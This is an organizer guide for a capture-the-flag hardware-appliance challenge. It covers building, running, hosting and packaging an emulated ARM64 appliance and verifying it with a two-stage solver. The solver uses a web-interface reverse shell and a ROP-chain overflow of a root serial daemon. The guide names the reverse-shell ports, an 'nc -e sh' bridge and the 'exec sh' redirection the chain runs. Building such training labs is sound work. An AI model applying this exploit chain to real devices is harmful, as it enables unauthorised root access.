# SIE-1100 — organizer guide

**Organizer-only.** How to build the appliance, run it, verify the
challenge, and package it for participants.

Run commands in this guide from the Challenge-3 root. This challenge has no
organizer signing keys.

For how the challenge works, see [WRITEUP.md](WRITEUP.md). For what the
participant receives, see
[distribution/participant/README.md](../distribution/participant/README.md).

---

## 1. Layout

The source layout is documented in the
[challenge root README](../README.md). This guide covers the parts an
organizer needs and the root README does not.

Two independent artefacts:

- **the appliance image** (`build/firmware/appliance.img`) — what the
  participant gets, and what the runtime container runs
- **the runtime container** (`sie-1100-appliance:latest`) — how the
  challenge is hosted at the event

---

## 2. Prerequisites

### For the image build

| Need | Why |
|------|-----|
| `gcc-aarch64-linux-gnu`, `g++-aarch64-linux-gnu`, `binutils-aarch64-linux-gnu` | the cross toolchain every guest component is built with |
| `build-essential`, `make`, `cmake`, `ninja-build` | the build systems the upstream sources expect |
| `bison`, `flex`, `bc`, `perl` | The kernel's build-time needs |
| `python3`, `python3-dev` | The guest's Python runtime is built from source |
| `libssl-dev`, `libelf-dev` | The kernel's build-time needs |
| `e2fsprogs` | `mke2fs` and `debugfs`, for packing the partitions and extracting the boot partition |
| `libcap2-bin` | `setcap`, for the capture helper's file capabilities |
| `fakeroot` | optional; sets file ownership without root |
| `cpio`, `xz-utils`, `bzip2`, `gzip`, `zstd` | the archive formats the kernel, initramfs and BusyBox sources use |
| `qemu-system-aarch64` | running the image |
| `gdb-multiarch` | only for debugging the guest |

On Debian or Ubuntu:

```bash
sudo apt-get install -y \
    gcc-aarch64-linux-gnu g++-aarch64-linux-gnu binutils-aarch64-linux-gnu \
    build-essential cmake ninja-build pkg-config bc bison flex perl \
    python3 python3-dev libssl-dev libelf-dev \
    e2fsprogs libcap2-bin fakeroot cpio xz-utils bzip2 gzip zstd \
    qemu-system-aarch64 gdb-multiarch
```

### For the Python tools

```bash
python3 -m venv .venv
.venv/bin/pip install pwntools==4.15.0 capstone==5.0.6
```

> **capstone must be 5.0.6.** 6.x has no `CS_ARCH_ARM64`, so every
> ARM64 gadget search silently returns nothing.

### Network

The build downloads source tarballs. It needs `busybox.net`,
`cdn.kernel.org`, `curl.se`, `ftp.debian.org`, `ftp.gnu.org`, `github.com`,
`www.python.org`, `www.tcpdump.org` and `zlib.net`.

---

## 3. Building the image

```bash
make build                 # on the host
make build-in-docker       # in the builder container (recommended)
```

The stages run in dependency order, and each one skips work that is
already done, so a re-run only rebuilds what changed:

```text
services/seriald/build.sh   the root serial daemon
firmware/rootfs/build.sh       BusyBox, guest tooling, the appliance files
firmware/kernel/build.sh       kernel + early-userspace initramfs
firmware/device/build.sh       the simulated serial peer firmware
firmware/disk/build.sh         the partitioned appliance.img
```

The stage-by-stage detail is in [firmware/README.md](../firmware/README.md);
the builder container is in [builder/README.md](../builder/README.md). The
products land in `build/firmware/`, the participant artefact being
`appliance.img`.

---

## 4. Running it locally

```bash
make run
```

This starts three things (see `firmware/run.sh`):

| Process | What it is |
|---------|-----------|
| `qemu-system-aarch64` | the appliance — `eth0` is the management interface, `ttyS0` is the product serial port |
| `qemu-system-aarch64` | the simulated serial device on the other end of the cable |
| `devlink.py` | the link controller — bridges the two serial ports and carries the port up/down commands |

The web interface is on **http://127.0.0.1:8080/** with the shipped
factory login `technician` / `sie-1100`.

The guest reaches the host through QEMU's slirp gateway, `10.0.2.2`, on
any port. That is the path the challenge's outbound connections use.

Options:

```bash
./firmware/run.sh --console              # the appliance console on the terminal
./firmware/run.sh --debug                # GDB on :1234, console on the terminal
./firmware/run.sh --snapshot             # private overlay; the image stays pristine
./firmware/run.sh --hostfwd SPEC         # change the forwarded management port
./firmware/run.sh --flag-user FILE       # attach a deployment flag
./firmware/run.sh --flag-root FILE
```

> **One instance at a time.** The appliance takes port 8080 and the link
> controller takes 4712 on the host. Two instances need different ports
> for both, and the second device QEMU needs its own serial backend.

### Flags

The appliance image ships only the local-testing flag. The real one is
injected at instance start, never stored in the appliance image:

```bash
./firmware/run.sh --snapshot \
    --flag-root /path/to/root.txt
```

It is packed into a tiny ext2 activation partition attached as `vdb`.
The guest installs it at boot as the root-only `/root/flag.txt`. There is
no intermediate flag for the management account.

---

## 5. Hosting it

The container image, the deployment contract, the environment variables
and the per-participant isolation rules are documented in
[runtime/README.md](../runtime/README.md). Build it with `make
runtime-image`.

One point belongs here rather than there, because it decides how the
challenge is reachable: **use host networking.**

```bash
docker run --rm --network host \
    -e CTF_FLAG='flag{...}' \
    sie-1100-appliance:latest
```

> The guest reaches the participant through QEMU's slirp gateway,
> `10.0.2.2`, which aliases the network namespace QEMU runs in. With a
> bridge network the participant's callback listener cannot be reached.

Each participant instance needs its own container, so their state, counters
and flags stay isolated. The container runs as an unprivileged user
(`10001`) and holds no product interface of its own — it only supplies the
kernel facilities QEMU needs.

---

## 6. Verifying the challenge

### The one-shot solver

The fastest check. It drives both stages against a running appliance and
prints the flag:

```bash
make solve-smoke
```

Against a remote instance:

```bash
.venv/bin/python organizer/solve.py solve --url http://REMOTE_HOST:8080
```

It fetches the daemon binary and the guest's C library off the appliance
over the stage-1 shell, so nothing has to be shipped alongside it.

> The appliance must be freshly started. The daemon **crashes** when the
> overflow lands — that is the point — and the init script restarts it.
> A second run against the same instance fails with
> `ConnectionRefusedError` on the control socket, because the socket file
> survives but nothing is listening yet.

### The solver's commands

The solver takes a subcommand. With none, it assumes `solve`.

| Command | What it does |
|---------|--------------|
| `solve` | Both stages, then print the flag. The default. |
| `stage1` | Only the web-interface stage. Gets a management shell. |
| `stage2` | The overflow stage. Runs stage 1 first to get the shell it needs. |
| `payload` | Build a payload offline and write it out. Touches no appliance. |

```bash
.venv/bin/python organizer/solve.py stage1 --url http://REMOTE_HOST:8080
.venv/bin/python organizer/solve.py payload --out payload.bin \
        --libc-base 0xfffff7e00000
```

### An interactive root shell

`-i` hands over the shell instead of closing it once the overflow lands.
The chain already spawns a shell with its stdio on the attacker's control
connection, so this only has to wire the local terminal to that socket:

```bash
make solve-interactive
```

or

```bash
.venv/bin/python organizer/solve.py solve -i --url http://REMOTE_HOST:8080
```

The local terminal and the remote shell are both put in raw mode, so
control characters and escape sequences reach the appliance unchanged.
Ctrl-D leaves the shell.

`stage1 -i` does the same for the management shell, before any
escalation.

### Options

Everything that varies between deployments is an option. The defaults
describe the appliance as built by this repository.

| Option | Default | What it is |
|--------|---------|------------|
| `--url` | `http://192.168.1.196:8080` | The web interface. |
| `--user`, `--password` | `technician` / `sie-1100` | Web interface credentials. |
| `--host-addr` | *(the appliance's own)* | **The address the appliance dials to reach you.** By default the appliance reads it from `/run/lab_host_addr`, which the deployment publishes, so the same solver works against a locally booted appliance and against a containerised one. |
| `--revsh-port` | `4444` | Port for the stage-1 reverse shell. |
| `--bridge-port` | `5555` | Port for the stage-2 bridge. |
| `--bridge-bind` | `127.0.0.1` | Address the bridge listener binds to. |
| `--timeout` | `20` | Seconds to wait for a command's output. |
| `--stage1-timeout` | `60` | Seconds to wait for the appliance to connect back. |
| `--work` | `build/solve` | Where the fetched binaries are kept. |
| `--client-fd` | `6` | The descriptor the daemon gave the control connection. 6 for the first client. |
| `--command` | *(the shell redirection)* | The command the chain runs instead of `exec sh <&6 >&6 2>&6`. |
| `--buf-tx-margin` | `0x100` | How much `buf_tx` exceeds the payload length. |
| `--config-path` | `/data/seriald/port.cfg` | The daemon's configuration on disk. |
| `--control-socket` | `/run/seriald/control.sock` | The daemon's control socket. |
| `--bridge-script` | `/tmp/bridge.sh` | Where the bridge script is written on the appliance. |
| `--daemon-path` | `/usr/sbin/seriald` | The daemon binary on the appliance. |
| `--libc-path` | `/lib/libc.so.6`, `/usr/lib/libc.so.6` | The C library on the appliance. May be given twice. |
| `--payload-out` | *(none)* | Also write the payload to this file. |
| `--no-fetch` | off | Use the binaries already in `--work` instead of fetching them. |
| `--libc-base` | *(probed)* | The C library base, for `stage2` and `payload`. |
| `--stage` | `both` | Stop after `stage1` or `stage2`. |
| `-v`, `--verbose` | *(off)* | Say more. `-v` adds what is being attempted and what came back; `-vv` adds the raw detail, including the ROP chain layout. |
| `-q`, `--quiet` | *(off)* | Only report the results, dropping the progress messages. |

For example, to run against an instance whose guest reaches the
participant at a different address:

```bash
.venv/bin/python organizer/solve.py solve \
        --url http://REMOTE_HOST:8080 \
        --host-addr 10.0.2.2 \
        --revsh-port 4444 \
        --bridge-port 5555
```

> `--host-addr` is rarely needed. The appliance knows how the lab is
> wired and reads the address off its own filesystem, so the same solver
> works against a locally booted appliance and against one running in a
> container. Pass it only to override that.

### Verbosity

The solver says more when asked. The default is progress messages and
results; `-v` adds what is being attempted and what came back, and `-vv`
adds the raw detail, including the ROP chain layout.

```bash
.venv/bin/python organizer/solve.py solve -v --url http://REMOTE_HOST:8080
.venv/bin/python organizer/solve.py solve -vv --url http://REMOTE_HOST:8080
```

The same levels are available through the Makefile, as `VERBOSE`:

```bash
make solve-smoke VERBOSE=1
make solve-smoke VERBOSE=2
```

`VERBOSE=0` is the default, `1` is `-v` and `2` is `-vv`. `--quiet`
(`-q`) drops the progress messages and keeps only the results.

### The Makefile targets

The solver targets take their options as make variables, so the command
line stays short:

```bash
make solve-smoke VERBOSE=1
make solve-smoke APPLIANCE_URL=http://10.0.0.5:8080 HOST_ADDR=10.0.2.2
make solve-smoke SOLVE_ARGS="--payload-out /tmp/p.bin"
```

| Variable | Default | What it is |
|----------|---------|------------|
| `VERBOSE` | `0` | 0, 1 or 2. Passed to the solver as `-v`, repeated. |
| `SOLVE_ARGS` | *(empty)* | Extra options appended to the solver's command line. |
| `APPLIANCE_URL` | `http://127.0.0.1:8080` | The web interface. |
| `HOST_ADDR` | *(empty)* | The address the appliance dials to reach you. Empty means the appliance reads it from `/run/lab_host_addr`. |
| `REVSH_PORT` | `4444` | Port for the stage-1 reverse shell. |
| `BRIDGE_PORT` | `5555` | Port for the stage-2 bridge. |
| `LIBC_BASE` | `0xfffff7e00000` | The C library base, for `solve-payload`. |
| `PAYLOAD_OUT` | `build/payload.bin` | Where `solve-payload` writes the payload. |

### The end-to-end harness

```bash
make e2e
```

`organizer/e2e.py` boots the appliance itself with a snapshot overlay and
drives the intended path, printing `RESULT: PASS` after reading
`/root/flag.txt`.

### The chain in isolation

The solver builds the payload offline before it is ever sent:

```bash
.venv/bin/python organizer/solve.py payload --out payload.bin \
        --libc-base 0xfffff7e00000
```

`organizer/gadgets.py` does the gadget discovery, and
`gadgets.verify()` checks the assembled chain before it is shipped. The
solver calls that check itself, so a chain that does not verify never
reaches the appliance.

> **The qemu-user caveat.** `qemu-aarch64` runs one guest binary against
> the *host* filesystem. The host's `/bin/sh` is x86-64, so the guest
> cannot exec it and `system()` cannot spawn a shell locally. There is
> no local qemu-user check: the meaningful proofs are `solve-smoke` and
> `e2e`, which run against the real image.

---

## 7. Packaging for participants

```bash
make dist
```

Produces `dist/sie-1100/` and the zip beside it:

```text
sie-1100/
├── README.md
├── SHA256SUMS
└── appliance/
    └── appliance.img
```

The target asserts that the package contains **no** launcher, no debug
tooling, no organiser material, no solution script, and no solution
mechanics in the documentation. It fails the build rather than shipping a
leak.

To check the shipped image yourself:

```bash
# the daemon must be stripped
readelf -S build/firmware/rootfs/usr/sbin/seriald | grep -c debug_info   # 0

# and the participant package must not carry anything else
tar tzf dist/sie-1100.zip
```

---

## 8. Changing things

### The daemon

```bash
./services/seriald/build.sh
```

Deliberate build settings, scoped to `seriald` only — see
[WRITEUP.md](WRITEUP.md) §7. Nothing else in the image is weakened.

After changing it, **re-derive the exploit's addresses**. The solver
resolves the GOT, PLT and `.bss` scratch from the binary it fetches, so
it follows a rebuild; but `organizer/solve.py` keeps the frame geometry
asserted, and the gadget offsets in the shipped libc are baked in.

```bash
.venv/bin/python organizer/solve.py payload --out payload.bin \
        --libc-base 0xfffff7e00000
```

### The Python services

```bash
cp services/appliance/src/gateway.py build/firmware/rootfs/opt/appliance/
cp services/appliance/src/management.py build/firmware/rootfs/opt/appliance/
```

They are installed by `firmware/rootfs/build.sh`, so a full `make build`
picks up the changes. The console's assets live in
`services/appliance/src/static/`.

### The frontend

```text
services/appliance/src/static/
├── index.html
├── app.css
└── app.js
```

Plain static files, no build step. The gateway serves them from
`/opt/appliance/static/`.

### The init script

`firmware/rootfs/overlay/etc/init.d/rcS` mounts the filesystems, installs
the deployment flags, starts the three services and configures the
network.

---

## 9. Gotchas

These have each cost real time. They will recur.

- **capstone must be 5.0.6.** 6.x has no `CS_ARCH_ARM64` and the ARM64
  gadget search silently returns nothing.
- **The daemon must not busy-loop on `EAGAIN`.** The tty is opened
  `O_NONBLOCK`, so a read with no data returns `EAGAIN`. The pump has to
  break out of the loop, not `continue`, or it spins on a core and
  starves every other client.
- **The daemon has to ignore `SIGHUP`.** It is started as a background
  job by the init script, and the shell sends `SIGHUP` to its jobs when
  the script exits. The default action is to terminate.
- **BusyBox here has no `setsid` applet** (`CONFIG_SETSID` is not set),
  so the services detach themselves rather than being started with
  `setsid`.
- **The daemon crashes on the overflow.** That is the challenge working.
  The init script supervises it and restarts it.
- **The `nc -e` bridge has to live on the `nc` connection's own stdio.**
  `nc -e` wires the accepted socket to the program's stdin and stdout. A
  bridge that dials out a *second* connection leaves the payload unread
  while its own connection sits unaccepted in the backlog — the overflow
  is never delivered and the chain never runs. Symptom: "overflow sent"
  and then nothing.
- **BusyBox quirks in the guest:** no `which`; `find` has no `-type`;
  globs do not expand in the `nc -e sh` shell; `tail -8` parses as
  `tail -3` plus a stray `0` (use `tail -n 8`); `od -c` is unsupported.
- **The build scripts have staleness guards, and they have bitten twice.**
  A stage that checks only whether its artefact exists will silently
  ignore a config change. Each stage compares the script's timestamp
  against its artefact.
- **The appliance image is 642 MiB** and the participant zip is around
  130 MiB. Plan the disk accordingly.

---

## 10. Command reference

```bash
make build              # build the appliance image
make builder-image      # build the container that builds the image
make build-in-docker    # build the image inside that container
make run                # run the appliance locally
make runtime-stage      # stage the artefacts into the runtime context
make runtime-image       # build the hosted container image
make e2e                # the full two-stage check against the image
make solve-smoke        # the one-shot solver against a local instance
make solve-interactive  # the same, but it hands over an interactive root shell
make solve-stage1       # only the web-interface stage: a management shell
make solve-stage2       # only the overflow stage
make solve-payload      # build a payload offline from the fetched binaries
make dist               # build the participant package
make dist-zip           # alias
make test               # build-layout and service checks, no image build
make clean              # remove final outputs, runtime staging and package
make clean-all          # also remove build caches; preserve venv and keys
```
